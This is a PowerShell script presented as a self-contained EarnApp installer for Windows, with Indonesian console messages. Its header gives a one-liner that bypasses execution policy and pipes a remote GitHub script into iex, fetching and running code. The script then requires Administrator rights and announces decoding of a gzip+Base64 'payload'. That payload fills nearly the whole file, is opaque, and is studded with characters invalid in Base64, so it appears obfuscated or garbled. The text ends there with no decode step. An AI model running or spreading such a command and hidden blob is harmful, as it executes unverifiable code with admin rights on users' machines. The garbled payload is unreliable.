# EarnApp Windows One-Liner Installer — Self-Contained (Zero Python Required)
# Windows equivalent of gf1.txt (Linux)
#
# ONE-LINER (CMD as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr -useb 'https://raw.githubusercontent.com/joykomuslimat-ui/REA-Earnapp/main/gf1-win.ps1' | iex"
#
# Local CMD (as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -File "e:\Project\REA-Earnapp\gf1-win.ps1"

param(
    [string]$ProxyInput = "",
    [string]$EarnAppToken = "",
    [string]$AuthMethod = "",
    [string]$DeviceName = "",
    [switch]$ForceReconfigure,
    [switch]$NewNode,
    [switch]$NoKillSwitch
)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host ""
    Write-Host "  [!] Jalankan CMD / PowerShell sebagai Administrator!" -ForegroundColor Red
    Write-Host ""
    Write-Host "  Cara:" -ForegroundColor Yellow
    Write-Host "  1. Klik kanan Start -> Terminal (Admin) / Command Prompt (Admin)"
    Write-Host "  2. Jalankan ulang command one-liner ini"
    Write-Host ""
    if ($Host.Name -eq 'ConsoleHost') { Read-Host "Tekan Enter untuk keluar" }
    exit 1
}

$ErrorActionPreference = "Stop"
Write-Host ""
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "  EARNAPP WINDOWS ONE-LINER INSTALLER (ZERO DEPENDENCY)" -ForegroundColor Cyan
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "[*] Mendekode payload (native .NET GZip + Base64)..." -ForegroundColor Yellow

$PAYLOAD = @'
H4sIAAAAAAACCu29.61obV9Iw+p+rWFE0.QYqRQGA7jvKSWAbZ.1nDSg0ScvIYhjdSg.toRa0y2BGZvn+S7i.u5v9Y
9/LvoF9C7uq.1rl7tdTCeDL7/YIT.kLrXedWqVef69tj/.5yyI/JhVjmfjRtzo.XwfjIJ5G3jSMVr5l.24/6Aw2yph
eNG5MJ.exeM++FtzF7PRiPW.OdrZ6zxj3dl47I/Y.E3Z0eRn0Am+kSr3y.xv3boD8dsOb4Khj7.rHSzWcbmKnYDJ4d
s.yhspwd/NOOwNY2gP.moG2ZQUvGFV6ozD2.+3oUsAa3HjS0F4xG.lc5tMO0NWKnVvnkK.teHP8zV2vNte328c.sti
79EVLqWHKyZV8.+OBNJlX/ow8NjGaw.qt40OB/70/PZpO9N./ej8Nhifi2LnvfCa.moRGf2Zv/PEMpxj3.hxUoVKlW
q+zkpLW7.xo7GI3zxHfUTjK+Y.F8uuvxEjmkyDcAwj.asymYWU/GA9ZH6bW.m47u2DRU4/N6vXA2.nrKbwGOhN5sOK
pF/.CVAwqEzDoT9m62wn.DIeBz8dUqm1s/I3K.er1pcOPL1Z5E4ce7.NcarjP0bP4LFuYFV.hZ76QTwUq7SPVags.i
2lhaeTju2lw7WOr.df6y0ht44yv/8YFu.4kXedWkFZ/IeIBt6.Pyu2scfWeDKbsm1W.KKzZb8UydWlijvew.uIMDfz
oI+663u/5N.0PMPPZid+ZamflZ8.HUY9/9jvhePL4GoW.+YnXh/7tYdhPPQ0R.LjlYrpRXVorNKAqj.Rg83uw1b50f
+uEfd.7YTjaTCe+YUVnOMV.7GlsFIAfKNMJRv4Y.IEKXfX/oT6sdP8KB.t8NgPD3wxt6VH53V.6x2/N4uC6R20Ng17
.4QgaEKXt5927iQ/F.u6O4trmycjkb0+DY./tGbUvG6zNgn9g6K.+5W3YTxlhfffn7Hi.dYFVYDn8qwiAsb8T.jsKI
/e6PRuEtu9ct.HO3xBpItPMlo4U3k.w64ZDbxrHB9SE4kG.vsk9hObxsXMSv2W0.cOz3f2LTQQStFK/N.ht4eM/5jN
VQqbBfY.9+z5Zjnd1M6dh5NZ.mUZ3UCm4ZKUi1qme.tFgFcCKT36rH3u1J.C+e4MwKswhu+h389.D1HZp/uVt8cr5u
AB.E8O6NNpt9q51uHv0.rgN46vXJ/r483O3j.o99+Z63DTrexv988.JoRbcI8v0a7CigKB.sc8c5e5wlGti2M8G.nm
q0W472d71o+Cby.7pLDL8AheNXoNPly.IuDXTwngvetdb+qd.yiNMlwEchletQ6bK.Us3Ti2AMLwBAO4kX.o/Aqhjc
7r9+cv27t.N403hKiqeHbhPeLk.89dWzdks6FenH6fw.9rDTOTDabR2ejuP4.Gi8EeNnd7DD7pbqt.RAnYFLzMjBKw
klCo.2h/hdDrN7kn7vPlb.U70WV0kl9qeziWik.3aEiohF/fFPv3MVT.//o4DKen/OPW5qm4.QdrhrR91BgD8pze1.
6sbpBL/H+F0O+uTw./LBxwNdDr+8GvHr9.7vzN8dFJ23ylMRbu.1Wx6+eIwfBVeQwnA.cZWjiw9wKzE+iGrX./whA3
H39ojnuhX3A.oqXipTeK4Z5duQSA.8PAyLvYZwNLLEq30.GsNJw2/cvjKAPeFL.bLgF7TH6jRiJ7dLt.F8LpqRDmZZ
W2B1QE.NPaZHc2mlUOgHlbg.fH3LKo/6Aw12us02.q8EFSJcNDB5vm+9Y.KK9odRnjERjhEeA3.aenav4YBV8Lx6K7
8.+AODFWOFA/965k3Z.UNxCXhyIG5qffiA5.EHze0gX2EysClpCf.TtSnd/QJ7qLDxqv9.5vleB74TgjJvK8RI.hY0
CICIf9hO/1ODL.SrF3ebUfen0fb1C+.1ysrWLnU9eOp2CN5.AMsc1VXG4ZSl7k/z.nb7VJUQUI+8WengJ.+A+/vvGn
Fbz14Ppj.iU5YRcIeQ0CErw2W.vCgRk4VRE8BRwi/v.hXoi0gwmc17tRsF1.Z+pF09J7oGmis42P.r5uvX5fpeXPcL
xX+.iAplVZGWjCpXrglX.r/6jdHr7pLxdqn5f.Lq7iAuIs3hcP8K0f.v6+dnWE/8uvmGeOT.47+pOSy/Shj8/O1R.p
7t6Ji4L43n76Bie.l40Z2OjV9ZSxvRTA.ACkbB9cTuKX6UPB6.NvTG9ax7wt0mrJ1j.xOW6/VSMt1hKTvCk.0zymiU
BbpVnsR/VE.e6IA3F73rhvs3QAG.o7cRWjgaIVQe+15f.jfHNbOzBzMScgUX6.hZV+h0ITeBoAuYxk.4rUXz4a60IU
Xzcrs./e/r47OCvdmiC4RZ.uePvD8dnq+Zm0Fjo.AKaXhgCpVE6UbSfK.8gVzlz2RR9W5jumn.xvEtCDjTjb1zNNZu
.dDrpxvjTeY1ZaGEa.zXzr9dEeYS5a82E2.JFb1esuTcc+xC0cT.qhO54PpVGoPkOxkA.VLCVFg5lAPFXcCj6.s+Fs
fFXPJDQzTsUA./tYnYTQtLCpQR6Af.A7tRn3hxfBtG/awq.RGA8q6+vp2q8XNAd.YsBwUGdXo/DCG1Wj.STCpjoBDl
ATRdX3r.2cZGrY7gUtvconaf.Pns+j6Cbv7g2h2ac.xQP7lPG1LhgI0K5p.fDOPAsGrUVChXr5E.g19gkazzWARmB1
kf.QbCcRIHJRK4kjiwU.ruJwV+zjqVhEfN+G.xU7gBXh6AjvTGl+G.KVwwC2TDsgirxJNR.MGWr9dU1tuk44e+h.NL
BkJ2M/7nkTH+ni.Dg0Augreb5yVsw7y.LKjukHygcuWzTTzF.85uqwUl3H2px/sQ7.vRzAk09je3us6TxN.rihVgDE
nVpSGS++S.IxY1alnoxkCCyfpb.Rv3N7Prvsuo/Nepv.ueon8BHMsAIng/6a.d0Kj8t9e5V8blR+r.p5WzJ8VVWapK
xEX8.LpgOSqtVAFP5HIgL./VRCEDCvrEBnR6DJ.oO8N2Y03AlZF3Wsk.6YJNnTFACx7rh9de.gHj0foWflLY1stO+.
HM17YErO6PVoirSu.9ehqyp4/e7b1zBoJ.gr0YCdBGs5gBlhx6.rFahoqrLEu6PSdq9.49OUSyZe4nOr+ROB.2VgfU
YTAbqKnfhDA.ZXHhR/AcevX4BIHC.VlIzGLofCSFXkiyH.MV9PgFlHshz3HceB.HcBdhaKxnf0WEPcR.8JtIQhoNIR
Gv99oS.Lc0lXdN40XzSOOke.VfZbh3ussQd8ouTl.S0ftTuvosLEPbAff.6H4gyLOhz4Vyc6kz.+76Q0MGFgZUmUHh
Q.uPIza37EqwI/vQXM.7EeMIwNYdMCSUvYJ.t8J634sHF6EX9dcW.XQV2zwSKI9ikGO5O.uNlxFE1cUwaHbDZk.MVw
9rHQRxB6jLRp7.QKHTPqxKRhifr5ar.i/otwu62xvYdQyJl.Pmk5wfe8923qWRB0.dDR4dQ6M9FlcM9bl.kRAoWgWt
O4ADg5Yg.pq6B/jg52EM6sFQD.NpipFQdIncQE1mtM.Dr7vX3qz0bRcsBql.eVDDfBr4Uc+C2QJN.820a0eN5sgHX/
GZw.D/V8siTOOvMfoOs/.td/e1+F3+17wAe0T.QfjDw5P7+vfih9P6.ibZMwRPyCNSAZl4r./j/Zao34rVX+dJeV.T
MEVQQUiyieoECiv.asS+utvqUIVVR7cH.Yd9nyOfTFLJVBlJa.llNdkOxGC9KYMTsD.7uyJZUrzTeGDOcUD.bzyDYa
8z63zRfN8e.fz35ySYgss40nAi1.znrMhdQxIAcA+++Y.d30R4K4wLx4FgBG8.2EdeugzLeLwLT1Gf.Ba+/mhhlfDX
wAfUg.fhKKp++YGCMfYuxf.QwEvguW+8iImB4hD./g7u2dvxCFgRRHU9.LyKxixZ4xVzgVbBl.mWum8G2zg/Sq8ayz
.u2d+m01wLHEY4cM8.cFVQiAtXvSJ0AgzG.IuVnDrkInHqUrMBh.hZ2BkoQqCkqkiX33.UakYXMymfh+7gXvO.PweI
x1eid/xoDGxr.s5Alg6GRqc7mDOsY.YPnGrxz6U6nfO56N.oOwbQDoTpqWWGf0o.+SBOLtWIu867gR/5.SjqE0qDdA
Oha747W.RLIZYnvwfH1mWaNc.MCiYwxQwvj/y4c9G.lf7Btl178ZDVNl+I.B5s/F8eIt7Iq6pKL.KxLZWemMfH/CAD
J6.IZCbwHjA2XrrTYC+.ktJvDvgf4FBgo8GA.XXLuGLDT7CNHdGNA.iqjY5KSRIfPjQnUl.vgtHfSTTS6bgTgre.5y
wQJ0fKKY6PmtO8.nhyIxemJ7SA5supq.DpApPhZIMKA/oQKf.vz1p6roMF/QFSikG.iC+AeiLqqh9cEfVi.6nsJm4k
rolrQd+u3.bBd2DUBL4G7Ecb1R.gMsCCAWRvqRAUfEl.rphf2x0WonYWSpdX.ivD7vLF70Do8b3Gx.LlcuCXlpfwIz
QxJD.AH13p40PfK7AquyH.PW9ENPzW1osfAQym.cFhZM556F6MgHsA1.6d4WvUypA4ILPvUb./X5E51kzGZ9qa1v3.
pdOq+FT+tHWPbAfR.KKlqBntS2/zhtEpn.S/XaAWjvTWW3FTho.cGvWDIEpn7ZFtCXW.SZaxO14xZVMdH/gL.3BLAX
33YpyF8LbXE.LVS3WwR2psLCKTBa.0wBZk8otyiFhDZGr.6HtsiNQK1/9qANDa.PH3/ZNyAa0gMjmZw.5fB7qcxl+k
fHrTct.4A/U3hd7s2jU/OjP.VRFhGa4F0rcTIAF+.PQ2m00lcX1/3JkE1.mASXd9UwukJsLl8E.PW888P4VEEtgvug
N./B6Q01U4Lv8CQhVA.3bqBNFjKfTIQhRh2.ikDmAv/COOQ85jb7.o/D9H8B5f4brVs21.8pRVLmOg+So9DtsV.NEY
AvMiewbNr7yN9.Zy9YZQ/oD5yqQIdp.unm/AXTKb63uztFu.k2jIjeSQuGAToXab.C0mzkVSqdaq26EgQ.kW5vLFX8
iV3AZg0T.MlaDZk+KZWiktz2n.ig51/u/8ix1CNska.1bZY7PdG6TckK6Q3./PgBAjmr1wGvNIGR.voPG6F1SOC1WC
lvd.FeSRFDX5E+dqfY2V.koIrdeCEJMSsbItE.sjrUsokuMeTEtF4n.D26Vtf0oGMKrYTgm.xEEiBCCIgOTePeyQ.q
AJxjDro3K6nXLcm.VPh6lPgWUuKBN8Er.6wLoyCgAKryEau41.pki9NcbV1GsslIxO.SjH9FXWaYgm/w/W9.S42Vrx
hQ5Bc+kMIm.huXIUdtpSMCDi2Lk.d7xLv2SIboGfVt/6.gJCMr2ODZU9qM7Go.0GQSOcMJDHpa3Qdw.gDIoMattbJL
8EPea.2mPxrO8NGN4JgNF7.gHz9auEnFsFyRmMB.pzR/OWi8/XlNmtVD.MamJLi/3YcegR2hm.y4E0axbW3Hy6wSqA
.XHGpWCXkc1yEOIEj.QsQprGYK2DPzPwZA.7ZnlCouwV2t8A7xu.BXALGjZCv6xyEgVi.KIB0cT/5gOBF7L8C.8rTX
9oAigzWrdPl0.gLLlczCMrIjnWEmj.UL1LkpXz+/K6lrjD.TVnyMeSgKwl1vAHm.caTZxeIn7PMezv65.QRwW414UT
Ka7QSQl.0+1Ohx7hbU64z3yg.mXuCR6TscKrlKoEF.EZtb1RqTZitaiGkC.D55/dWEXR0gdHkIF.1LmX1BQKemTSMK
fC.uVk0wtGGMWtGDSRF.9o92GvuNdnu30W3I.ioYZDRYsp3kuY3Tn.xGAtIv7UqM0jsBNO.7sRW6Vlxqx6+axYM.4K
BQvOoB6cWloKNw.6I0UKCRANYVfNE1E.0+v11nsBfaxsVjef.VmobtcrVix9/6P3g.9atASBXEAnWbB22+.IPwhftS
yvebHCWCb.SiPqDZBXcFexH577.HwsaKrPgvzi+EAzC.ziAY9WmVnA0do5Eg.zBzniRLIgto8gzbP.4gtQ3mZxzXC1
PH+6.umhLbVHq+ILg/jEG.nNGpgQ2S3dLRlS0o.ebywkgAwAT6RIVls.ojUD7sYXeg2ckGci.FMd01txbbkxyMfZR.
wB3DdWowIgZA6yLy.opJ6la3qJrMM29w4.pLvZSaCQ7ma8FAax.refWlq6GfDeyyhXv.uv/86VfALjChecgF.50tGg
Q7Uou3YHwW/.XAXTweyClDMfP3gx.ynln66qP9QhmAxxk.vD4Cvj6erssrZz1r.rZJYRG8Ff6OlgDnw.UrKy8WYzzo
mbpnOP.umonddJV39/PP++O.0z7Vp/0VUpt3GuqX.P/VT89Q7YCLj0IuJ.rc1ZzqUPvp7F/NNv.lEujgC2mLVfd55/
b.uiZQwDuyzJ9/fk2T.WAdhK9qZd/CgF2lq.m1hmR8ls+YgxkNyL.y+s8zqG+vb2tijEA.x7h+MQPIj9f5k8pG.tfa
0WkudKFGeP+Zf.8hxRq5rxeJrzeN7O.PZ6ymdTpNFf4AaQD.4aolSYdbTjo8xoCX.IR1uNTLRbSyPRm5N.NLIQxM3S
jwfmGaiK.r9laFlQtjabEScrG.UcZExUo8zhzNztOI.76lW9iad3oJxPPVG.I4CTkiUeqfzXr83j.n7mQBId6Dl8RD
daq.P8BV++wHS1TfH/0d.rm94LZjeY8B8wiuJ.mF6FHZwGGSiuVbd7.XLC439pG9py5sQDv.WpgL0BfEP6kH1RvU.d
oS2XF3PS4tRUjXS.Em9c7F/xJYv8+DpI.rmldNVwwbKssCYxy.mkiLYfQrUxbzbIN+.9M2kmfwObpe2Xce3.WjQOc+
hGd8JdQYxq.zdhF8blWff7jZsGy.FLEFNcLwcISNbev9.vIiCq8G070092lIA.pWnQW7cBSYxBk7LZ.t4jswXAqKeR
sLCnj.evAKu0TmGk5E/+ki.jv1IGQ3jD0l3M6Tg.KcmMXoY8CMiAUNsI.n2PzxAgVaucCHRQD.z8b92WAOhuDQTuTB
.K9p4NL5kO7uHhPlT.tFhK3OqQHwKIlt4f.wI6d1evHaH9TmrtR.66x28GqN1QBSD16V.JYL7OlLmpyRlJoM1.rsDh
jh6sBJcqGdgz.abHT2t8/77xrdXfe.su+YpVl7/MElCEvt.mJK6X5Q7SUF9rF54.w8IC8wmySQ/GvsH2.FrTJ/3ax/
VZwtQVt.3A9P2/ZTtL6GpyeJ.so1OB56+k0+bv7Wb.O93m7vlu6xg+wIpt.WyoEWSy1ztvaWqqw.wjX3CZXmJ6Yn8g
Qw.lvl22yqLsCuVRa2j.KiIjAEYyaWqMRtRC.Sa3gmm4WPipXsvKK.TWCQC97Ui6786TkQ.RuiHt2Z57p3jaaTn.c7
cDj9EOBzvlU1DX.W/sVdSzPAPq7s1GA.jJS03CGDouuZx+AB.0BpwlNHUlBvifz2z.JhoE98vWQ6lO4hoM.xxwIV5w
UdRkuX0Yw.XoXRSbTG9YPaHAkv.S4nrsNg/Z8GNh9tQ.ZzFZmXDHghhuU25A.cXVZO+/7vRDl6/EA.j3iG3/8TdjnP
v99Q.+kBRsvGNfKHPqOZz.rOaOp3h6GMvrfrpz.dPi69QaOYvet5WuK.rdhepcfN/aPG7vnr./cabdMlq5ONlwj1I.
pW9nulhaJLZS7Ozu.ZVfIsM4SVQEmzNna.VYWzbOek3Tz+tdU5.Oj5HEKIyot6pAUBQ.Wgy+0909OummC+tx.W2Xh0
pxT9tyPZNu7.h53zV42dPbjDaLXt.eY7j8wuvN4Sb8QMQ.nNh84/hNE3FgwtWX.t2/hEmj76N0h7Yyr.cALDrJgOs2
rdbLdZ.LNBqM3Nhaz++qNbQ.Bqsm3h80OnvG+81n.z6qbz56iiZbld5vs.wfS+BZjqHv9+vtvc.b/wuij0DkHzb3Nk
7.B3YI9q2xjw9rGyvF.g8Zv568brX3d4iZf.U7hagBjriIcvS4UX.VfrHiVn6VyjLVptt.7d8sr7MMMxH7ZcJU.xH7
pNhdJtnDJKYbq.tV+gUAlcglRHOIL7.cEdPjBt0yPewjHgn.ttodPfCyersHC9B6.Y+1UQb1sHzd/Ped3.Le2m9fKw
2dyFo9ow.+uUsgyzQbJ+3dn8z.m95Q79QNfb7TgJW1.W0bF6Hm3Cb+Qokx0.CwMWtr7nWE5Rxm4J.nDhQD3GklsjBd
qfW.wRf2ter8Or7SMj7u.LVt4XyTScxetyCrC.i271Dn4qBweVfp+9.fVu/vq7H8WoZYy3E.VylPCGpJK7lZo99P.u
vgmcFPlV28088UQ.8nj9WlYgempoiVLZ.D6+QdtGTnECXa+QE.8/wpTNn7+OpuSmTd.s82nmy9ebOQybsJG.UpZNl4
EQRHFKE8vM.Z00Uuw41OWd+GZjM.lxqdk/2awjUqJV/S.8pL32cU3wLkt7l03.hCKwlO+1mMLCHciy.X0rb6BiBR5D
HFVRc.wsvTIuX1xUzODsKs.gtu+CodC4MBmo6nh.Rk6gEycWJ91g7qlp.yUHk3SKZi6ID3kk5.ASR8YGhnJsviqHsK
.VNP+6KLYA7zSOQc7.kpVLwtFsZLdWNt3R.Ct+SPMM1oMV+7glD.Plr1OW7vKd8T/C33.j9e2IKLjAavQ/DgB.NOb3
OTprtfXBDSam.5Q58zWnfZVviZGNu.aDHj4OcFysTmcl7x.y0GwbDi5ku1935Zr.cUNs8qZ9aVje5QTa.R4DFDOhx8
LGrTkyG.Y0du1MX4BpNCuoKx.DClxktPsyOxGX0hZ.GMs+X6IzYp4XjNSE.gIcGVJENLGa+NRSt.0chs1nsO6qU+fZ
RB.t2mL5QmLzQMmn9br.rRiphqOIrEJLUMoA.eeUyK74LP+Rmygs5.LltDOPCGfoWYzpNo.pEcwMGz1Jsbnmfn8.1v
gSA67hcby4Y3jB.whEzE9zkiIufeKV7.IEaLJXstYAUxrkXy.4eS2/LL4aYCubZP7.Qhqb2W3qguaMyQFn.cBcDBT1
6AwB16905.KY0id/9Q9v3H9LWy.C9iHnIM43xt8ZAXh.U7K+UWAVYe3+2rsO.RnfcW3iBnX9aMZc+.MefVFhq5Xno9
gLvA.i8kMULNNSLO4Kh0C.cL8NJ4vfQ2tyFoXE.IbYH2gkjpZx7+Qm1.nzjbgLQr3EcBV+nA.B6josSfWwMXD+3Sb.
efWMtCEZtIcBBC/t.BZST1GwFtSMnn7CK.tFZZlbWf21UuW+O+./1E3z926eb2Av8wi.xJIj15bz9ymQPe5P.KOYkM
E5OaO19VWeU.P88hJSeE0PxN2Oil.PFDSZLCJOWwkcezH.4ehGYEaT+MHwH0nj.ZfUwl1m9HKCqdO/a.Tg/GnHAT2B
3H3CsA.2TkxJ7x/9JAW7ZeN.nMiPlyAbWr8No+HD.Fh5Has4Lv1dbbdFX.NxQe7/MWn8O9uf7I.nL66w6gBhFBM4tO
4.dK5u18RxEwctHacG.qVN0xacvV7cpItHy.8cPS5N3HhUfqf5eP.n6Z/BQJARtHSz/Gm.YTmy24URsWuOF2us.9Zq
pxjI6TNFUy/aR.1W4C+ElZgGCWWv0E.6Z+e7wOX0h4BssDd.2Zh6j0t8i6ezccve.5Qc7dqYqL+PcyWmD.Xg3lgPLL
pvrCQx2o.oc6DiswRS3Gn2LVn.BBlGmxmDMgZm+QI4.us6c75d1venseg7Q.5l+Cf+ecHzRJE5+V.aEjk4ybjyUE17
vNm.wTkPQaog/U+F65QE.AO6bV6QCMI68wXsn.9AcpzJq40NAgK05w.xoJYafS9CZqC5fYU.R/JlFvML7GSiCQtu.y
WaRxvfzQhHSwK5m.QZ+HI1RU3ht4lJSx.XNGsgb95u7d/UD/t./A4AcHC6M4siGC+O.NgpHgLZORSCA+LTb.mwST0z
bGVPZRO3qq.mo9PqVOb0i5y65TD.mIunkyy9sfBiLE4O.3mhEWSoADTPxo+kd.s+vL6AP4GwftR+44.AuWqLjHHMgR
9oABi.aIe5pHoccx9IXlWR.e2oZOEaBdVc3aE7m.qVy1mvTjhGMkB7Un.20lOwCTXJZ1+nqLR.Fd+Aq8MZBg5Z6bbi
.3UFvwgz7LM2jU7DE.zgSmWVKbknZd5fMg.RoMv30JxyBeLM4of.uC0cLCZ0Pe2GFW6h.RiGVJGdX4mtYRnZ3.AqDy
NIc0BLsuJbHC.Gu8vt0QEGJVhBdqQ.oTUsPLTyn4AzOg8D.7QTEMktVmCnvTtJl.8TSEaen1cQpFk4h5.EWaOvFthH
+kQkSa1.xJVj73YpTYQMeIld.pMSd8lJQY/gs4fJ1.FF4TZFoVtCgVawq7.QQ6qLnRosAFQJkPc.rgfT12ghIBjPwA
yc.9qUShAFcXS8LKtg5.Gqb60ySk5NIdcRpL.D0wiFg7l5iMVfm/q.dsB/0MCTY35pD6Oc.cxILsZ9lfpgCzRxG.iM
FEmMmtX45m8aAP.F1Ymq+VEUAI8K612.N2yh6tLFHBUvEqy7.YocBX6IXrU+8U/WN.L/l40i4Kyuh9I4q8.O7Q4xEw
RWPaibIl2.ucr0/atgKkZD+Qe6.4QkMaGsTiq+l6Ew5.aqwJA2+XpN71xhvZ.o060CkPkY3s/C7B1.XiPXOEtZKzD2
b7Fs.uSqFA6VyStzV/Ngb.zfp+H4mAY0x3EcuF.fn92VvT5252gHylZ.+bdylky87QMFEa/v.tHaP0Up0GrI4jFBZ.
gXY7Iwo2xUmMiJpn.Xi8KAcAlvV1Jcq58.jSjYACyBScoaoT7G.U27O7ByhjZKobJZO.UoX95C3KiJ/rqwZB.PSGZu
Cvkp2DO6X1O.3ZxzEFy+PS94KMeW.6QiiW5tmQ8HkcHbN.NNGhT4+chi5LjApT.nfIhyHAhEvY3DJds.+ejja/EDqz
UYsdIW.RkQTDcDtULlAVGiU.MsZHlnSMqx5xpLws.DUUX8uERJwd58Ses.VKpc0FZiwXQPBs2l.oQao0vftzs4MbvJ
r.TlucvfzESMWnmv6J.NXlkD+zS1NkWBQRv.E4JVbX62xPLUFkYy.7PMBFK/96EpUSsJr.cEPAyptNadB5Rbnl.nJt
FvXZwwzXZdInI.Yu8rtTOMqwrrUktd.xnIMC2YvG1YLAA+a.ag2S9xx/x+0zrCFk.9K5GqBp2KsaLAh/o.9ZK4Ep1t
wojsjpzL.yLtJLaO1XKIRRzQe.6hR1msVSCl2rahXX.S7MLXPxChhpVL5lv.jIPpeckCT5THlREq.X5SqjHz2dPPHp
z8+./2Hzx2dlm5DMN4cE.Yi24rBKoKVskPJmM.7iraXM+wJOJCelM1.iU9Q3wHPLsJwBDfG.2LsY+XuxUSiSGhV9.b
2fbhMn6K0kkzh+n.Nt02hyMFGzowQuF+.Ibn5jxV9z5YEWAPY.Nrq3lQT7rPAeTde5.5foZOwzH3nCKc3DY.tW+Uqy
7g4rsmtlGs.JNBYCAefxOaQJlbu.yv1nWPttYwOMMLFY.kax2rAlYPMzKYy6a.oB3aXsyDU0pD6F3/.EtAvcJjKIvo
CNjuq.0G/W2Ou2XqObiLA4.j8LLYES+F7MphZkN.2K8H6/vdzk7ZxXJd.3nZueoLhkpEjCweT.GJ4WcrBTvLqwVMPP
.irtFODvmge0QzJiI.RJinC2M/O3YYxzbN.Dg0ZxYddinq91p5d.jILeWjsKbsgqsUmH.oc+60WwOGW7GZuNr.f3jU
bdZZa5wyQl9j.r0Zhb8gi2NmYNfbf.NX7nAfqiAEPFUvYp.elcVLb3z2QyoAv+j.BxehReetUxxmospI.XS1wVRzWR
dUKDNtD.N0QWRsEVafiBv70E.NpQZtsispO2Oyww3.YBSGE7SUhjebPwhD.gBdlFsTssIlOWRc4.A7+f6gXoUXKXZp
gq.r3T8eqf2Y+3FOsaK.rdDz8hrbfbsDyP35.D5XnL/AbcP0lYUu8.LgyJ68+2ymuiaUYB.9Uq80YnS9a5b4V2h.HR
y0tMGtayeZ7BE3.9vdZOB3AURBxoXgM.dGgG33D/Ckr9x8LZ.9AK9pADc+SShzVf7.Rzt7zV3T2eAbjiLG.IeYaJNU
0tUjG0oL8.rtQ2n1t3BBpPS+l1.hfbgB+ud3JXN1O0i.qCA+ThqmNs2u1zcr.l/4Pl/VL+Jn/C3u5.9Hsb9XplcWFe
o6zm.Ccw0V0Xznt0MjiUT.EuaT3rgx7rfGl5Gn.B12T9ibcpFxDHX19./qM0e1+vPacnP2xW.a8/5g02+VvjghVFk.
c/OpaOMpfbVXcH1r.s1C2IkAKrJ0vipw5.ByINdAPYMlNooFal.6OhIwu7uAZlx448Y.Hf8SfBxjnE44KusI.zQjdc
JNDMUZB5mco.czBPKcYuh+MCp0NZ.aacuCjPcrHQGqOx1.Kth5d6ddSF8lfygE.WeFWkZR1T8J8RXjx.c5RVEU4uTP
mTVFRi.QGjdbItOgJSvpE5F.rvtr6Qme7H7NCULr.Zlsc9Mn8BMG38ozA.8NlTnskA7qk/fzGe.bf0py1Ggfm0rFRt
f./MlLg/jy0VcmtRZy.UhIj58WveYm7zSp3.gotJHlW5RerBdH4z.fd3MXLYCgUO1bm+C.CJtz3hZGs7C2gSYF.3Zs
PRxo9EIoUlW38.yJcTKVHY+wp68qn7.FjEK0Db+ZIo4ktMK.rTagSO5OiLwRp1WQ.NkAMGisC4QFw8Xvn.kRDkQ9Ch
NmUjXAJT.oHtva+vHDRc+sQGs.lHXz6g3IDVSojaHb.Siw2XlA4FSDsaHGf.bdHl9LD1BQQA48Fp.xn/OOmcuoa24W
oja.l11MCbDGaho0qlrQ.pY6Y4JQU+2lWeGI7.VBQnSgWkihsvQy6V.fZlIRgK1KCJpWaSs.FQXxKNcqRXoNLwtJ.c
cyEkgHJzD9mLaqD.gjSxjqmaoSmLdWhy.lga4tpztfHj7crhb.Gv6y4FDtvgGDYgnz.CkruTZGFRLAp5IrX.d8lDZj
MWVCVCZYIT.E9waMWsc2QIiLj/s.8D8OceakPRYg1+zj.THzC8x+/AMUat2ZO.tFDsj2Oosu+N8927.D1noRyH8vnC
piQpc.fkHV6uTGsjaAt3YO.cCR4X5EgRwXSfthi.YnOPtpZibF9+XT0i.OJoUGJcmrKOxHcq8.EuKP0r/8KOTPRr43
.fCB0PgLtnX2LG+KQ.fGcxKU9GQe2KU4L8.2qCsuZy0dGlnhKqy.t974zqNoFE9E+JoM.STG8h3O+jkIykSY0.+Fcw
HsqUdEmbZa0e.EBfiY8rW0zJ1ewxk.gyPINttj4ChqTaSp.+oSrJbhNMw8ldoBE.xVMjvFNCXDztTTJT.DWBeIx+IA
eg3kXKg.6EWkroTa1Vf+VTAW.HiElY0hiNGQBIf4Y.astwSA14UbUR3417.77xgChvXH/lV/Hg0.9kt6BmssaWnGE8
kM.KVg5eZzTSJqYxEyM.w4vKWhxM3Ul/SnQT.suZfpdxiBt0lNUXh.cIFPjfbPvE/vFk+s.4PYuEBvldn0ruy2w.xO
6T+XtJ73eZ765F.aTqDEwBMIbk0G5Nq.kVBLqfgpmNChwPNg.KPccTkMr0hJziUQl.mXZkMty91BHKNlVV.1SEd153
Lq5MIOWTL.pZBWgtaAFWfowCcd.BAeFpO3EV0+TohIn.2/GjVAzkYHLz1IiJ.TM9iwgmpp4PwtuJj.BJzkGxQrJJ8l
swBs.s+fJIionAAYXSb7U.CVrMlf6jkCw3o+WH.Uv7kD8OEuDwvaB7P.AlPSy1L5EMI2FP4Y.F8qJVDCY4WXz5+9q.
iQZ6mbb32gH7SDhF.i6Qucw2yFeo4Z5Ug.VmZUB97YuyJtThUz.+F2TB2aVohBhkvuo.z5Non1ebJAfBlwdw.00EdI
69s8TyZSPu+.7LIWVdahqfSNho93.Sc9NLBorZKddgXUy.HQJCM5dyycm4Onz9.5yKOtH+2xBA6MsA8.A+6sdhEAcP
yYQQWG.XUhH9MvXji83Rmdj.yApKkPIH28GTXWle.EfHy6U9Ccz7FTVSB.e97bgWnOLBpBBKvZ.1qYA4gly9exvRjO
c.jV9JYEM4qk2BEKHf.PMjPRpeLgmV+jexP.fMxfmgAqmDwg/VMw.Wcr3Eopn53pyhKnM.hEvKsKjSS5q+cclo.SkY
K48Sr6lsvbn4M.EhZYgmRKlkUCt1T+.Kf0CKTLEq9BQ6RmR.kpp6dU9qbibKL04p.aR4GtQjbjiUkBk1k.4ZQ5S8UJ
R69WflHn.S8lpZ/csyxA08dRp./DYmoy3qwybMEoYZ.UHCxSUbMdZ3YF4a2.iJ1oDV+nwUcPWYzC.SGx6g1y5YGLtN
Sqn.TY4SdiDY+MRhbpTI.Vwq1uA9EDvNpxe+J.NNpnrFhSLWDSRpXj.tSSiDPIMUmRRlLYd.SkbDiGdwDaeWAzuQ.e
5JYhBVz8rFpqZiO.NwNXBxrD+P3G+C4r.HrFYb2oty6RLxilL.LmtqD2AYpi1OCnEd.8wF9wVZkhljpZDWc.P2aUc8
